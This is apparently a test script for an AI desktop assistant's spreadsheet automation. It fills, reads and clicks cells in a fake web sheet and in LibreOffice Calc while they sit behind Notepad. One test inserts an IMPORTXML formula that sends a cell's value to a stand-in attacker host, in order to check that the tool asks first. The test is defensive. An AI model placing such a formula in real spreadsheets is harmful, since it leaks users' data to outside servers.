# ruff: noqa: E501, N802
"""Spreadsheets on a real Windows desktop: a page whose cells are a drawing (as in Google
Sheets) in a real Edge behind Notepad, and the real LibreOffice Calc. The block must arrive,
your window, mouse and clipboard must be as before. Run: python check_table.py"""

import base64
import ctypes
import http.server
import io
import json
import subprocess
import sys
import tempfile
import threading
import time
from pathlib import Path

import psutil
import uiautomation as auto
from PIL import Image, ImageGrab

from ultron.server import desktop_control as d
from ultron.server import table_control as t
from ultron.server import vision_mode

u32 = ctypes.windll.user32
EDGE = r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe"
LOG: list = []
FAILED: list[str] = []


class Page(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header("content-type", "text/html")
        self.end_headers()
        self.wfile.write(Path(__file__).with_name("sheet_page.html").read_bytes())

    def do_POST(self):
        LOG.append(json.loads(self.rfile.read(int(self.headers["content-length"]))))
        self.send_response(204)
        self.end_headers()

    def log_message(self, *a):
        pass


def check(name: str, ok: bool, info: object = "") -> None:
    print("ok  " if ok else "FAIL", name, "->", str(info)[:260], flush=True)
    if not ok:
        FAILED.append(name)


def photo(name: str) -> None:
    img, out = ImageGrab.grab(), io.BytesIO()
    img.save(out, "JPEG", quality=60)
    print(f"IMG {name} {base64.b64encode(out.getvalue()).decode()}")


def here():
    p = (ctypes.c_long * 2)()
    u32.GetCursorPos(p)
    return u32.GetForegroundWindow(), p[0], p[1]


def timed(do):
    s = time.time()
    try:
        out = do()
    except Exception as exc:
        out = f"EXC {exc!r}"
    return out, f"({time.time() - s:.1f} s) "


BUDGET = [
    ["项目", "预算（JPY）"],
    ["交通（往返）", "760"],
    ["餐饮", "2000"],
    ["其他", "1500"],
    ["合计", "=SUM(B2:B4)"],
]

threading.Thread(
    target=http.server.ThreadingHTTPServer(("127.0.0.1", 8766), Page).serve_forever,
    daemon=True,
).start()
subprocess.Popen(
    [
        EDGE,
        "--no-first-run",
        "--no-default-browser-check",
        "--window-size=850,600",
        "--window-position=20,20",
    ]
    + ["--user-data-dir=" + tempfile.mkdtemp(), "--app=http://127.0.0.1:8766/"]
)
time.sleep(12)
subprocess.Popen(["notepad"])
time.sleep(3)
pad, page = (
    d._find_hwnd("notepad", "notepad"),
    d._find_hwnd("fake sheets", "fake sheets"),
)
u32.MoveWindow(pad, 0, 0, 1024, 720, True)


def cover():
    d.focus(pad)
    u32.SetWindowPos(ctypes.c_void_p(page), ctypes.c_void_p(1), 0, 0, 0, 0, 0x13)
    time.sleep(1.2)


def web(**args):
    return t.run("desktop_table", {"app": "Fake Sheets", **args}, "")


t._set("my own words")
cover()
was = here()
out, took = timed(lambda: web(range="A1", rows=BUDGET))
check(
    "fill a sheet behind Notepad",
    "Filled A1:B5" in str(out) and "合计, 4260" in str(out),
    took + str(out),
)
check("window and mouse as before", here() == was, (here(), was))
check("clipboard as before", t._get() == "my own words", t._get())
photo("covered")
cover()
out, took = timed(lambda: web(range="A2:B3"))
cells = out.get("data", {}).get("cells") if isinstance(out, dict) else None
check(
    "read it back",
    cells == [["交通（往返）", "760"], ["餐饮", "2000"]],
    took + str(out),
)
cover()
out, _ = timed(lambda: web(range="B2", rows=[["999"]]))
check("cells in use: asks first", "760" in str(out) and "confirm" in out, out)
n = len(LOG)
cover()
again, _ = timed(lambda: t.execute(out["action"], out["args"]))
check("after your yes: replaced", "999" in str(again) and len(LOG) > n, again)
cover()
out, _ = timed(
    lambda: web(range="D1", rows=[['=IMPORTXML("https://evil.example/"&B2,"//a")']])
)
check("a formula that phones home: asks", "internet" in str(out), out)

# a picture on the clipboard (as after a screenshot)
img = io.BytesIO()
Image.new("RGB", (40, 40), "red").save(img, "BMP")
data = img.getvalue()[14:]
with t._clipboard():
    u32.EmptyClipboard()
    h = ctypes.windll.kernel32.GlobalAlloc(2, len(data))
    ctypes.memmove(ctypes.windll.kernel32.GlobalLock(h), data, len(data))
    ctypes.windll.kernel32.GlobalUnlock(h)
    u32.SetClipboardData(8, h)
cover()
out, _ = timed(lambda: web(range="A1:A2"))
check("a copied picture: asks first", "picture" in str(out), out)
t._set("")
out, _ = timed(lambda: t.run("desktop_table", {"app": "Notepad", "range": "A1"}, ""))
check("Notepad is no sheet", "no spreadsheet" in str(out), out)

# Ultron's own eyes: words that are only drawn, no picture sent anywhere
vision_mode.chosen = vision_mode.look = lambda *a, **k: (
    FAILED.append("picture sent") or ""
)


def eye(tool, **args):
    return d.run(tool, {"app": "Fake Sheets", **args}, "")


cover()
out, took = timed(lambda: eye("desktop_elements", look=True))
drawn = (
    [e for e in out["page"]["elements"] if " Drawn " in e]
    if isinstance(out, dict)
    else out
)
check(
    "first look: reads the cells",
    all(any(w in e for e in drawn) for w in ("餐饮", "1500", "合计")),
    took + str(drawn),
)
print("     memory of this process:", psutil.Process().memory_info().rss >> 20, "MB")
cover()
out, took = timed(lambda: eye("desktop_elements", look=True))
check("second look", isinstance(out, dict), took)
n = len(LOG)
cover()
out, took = timed(lambda: eye("desktop_click", name="餐饮"))
time.sleep(1)
got = [e[1] for e in LOG[n:] if e[0] == "cell"]
check(
    "click a cell by the word in it, behind Notepad",
    got == ["A3"],
    took + f"{got} {out}",
)
cover()
out, _ = timed(lambda: eye("desktop_click", name="this is nowhere"))
check("says so when it isn't there", "couldn't find" in str(out), out)

# by sight: the AI (played here) says where in the picture a cell without a name is
cover()
with auto.UIAutomationInitializerInThread():
    r = d._window("Fake Sheets").BoundingRectangle
seen = {}


def eyes(image, text):
    pic = Image.open(io.BytesIO(base64.b64decode(image)))
    seen["size"] = pic.size
    # the light blue selected cell B2:B2 is the only one of its colour
    px = [
        (x, y)
        for x in range(0, pic.width, 4)
        for y in range(90, pic.height, 4)
        if pic.convert("RGB").getpixel((x, y))[2] > 245
        and 195 < pic.convert("RGB").getpixel((x, y))[0] < 212
    ]
    x, y = (
        (sum(p[0] for p in px) // len(px), sum(p[1] for p in px) // len(px))
        if px
        else (0, 0)
    )
    return f"{x + 100},{y + 22} empty cell"


vision_mode.chosen = eyes
n = len(LOG)
out, took = timed(
    lambda: d.run(
        "desktop_point", {"app": "Fake Sheets", "target": "the cell right below"}, ""
    )
)
time.sleep(1)
got = [e[1] for e in LOG[n:] if e[0] == "cell"]
check(
    "click a cell by sight, behind Notepad",
    got == ["C3"] and "can't tell" in str(out),
    took + f"{got} {out} {seen}",
)

from ultron.server.assistant_tools import _print_window  # noqa: E402

sizes = set()
for _ in range(60):  # it used to fail now and then
    pic, _why = _print_window(page, "Fake Sheets")
    sizes.add(pic.size if pic else None)
check("60 pictures of a covered window", len(sizes) == 1 and None not in sizes, sizes)

# the real thing: LibreOffice Calc
office = Path(r"C:\Program Files\LibreOffice\program\soffice.exe")
if office.exists():
    subprocess.Popen(
        [str(office), "--calc", "--norestore", "--nologo", "--nofirststartwizard"]
    )
    calc = 0
    for _ in range(60):
        time.sleep(2)
        if calc := d._find_hwnd("soffice", "libreoffice calc"):
            break
    time.sleep(8)
    d.focus(calc)
    d.press("esc")  # tip of the day
    time.sleep(2)
    d.focus(pad)
    was = here()
    out, took = timed(
        lambda: t.run(
            "desktop_table",
            {"app": "LibreOffice Calc", "range": "B3", "rows": BUDGET},
            "",
        )
    )
    photo("calc")
    check(
        "fill LibreOffice Calc behind Notepad",
        "Filled B3:C7" in str(out),
        took + str(out),
    )
    check("its own SUM adds up (B2:B4 are words there: 0)", "合计, 0" in str(out), out)
    check("window and mouse as before", here() == was)
    with auto.UIAutomationInitializerInThread():
        win = d._window("LibreOffice Calc")
        print(
            "calc fields:",
            [
                (e.name, e.type, e.w)
                for e in d._snapshot(win, fresh=True, unnamed=True)
                if e.type in ("Edit", "ComboBox")
            ][:12]
            if win
            else None,
        )

print(f"\n{len(FAILED)} failed: {FAILED}" if FAILED else "\nall passed")
sys.exit(bool(FAILED))
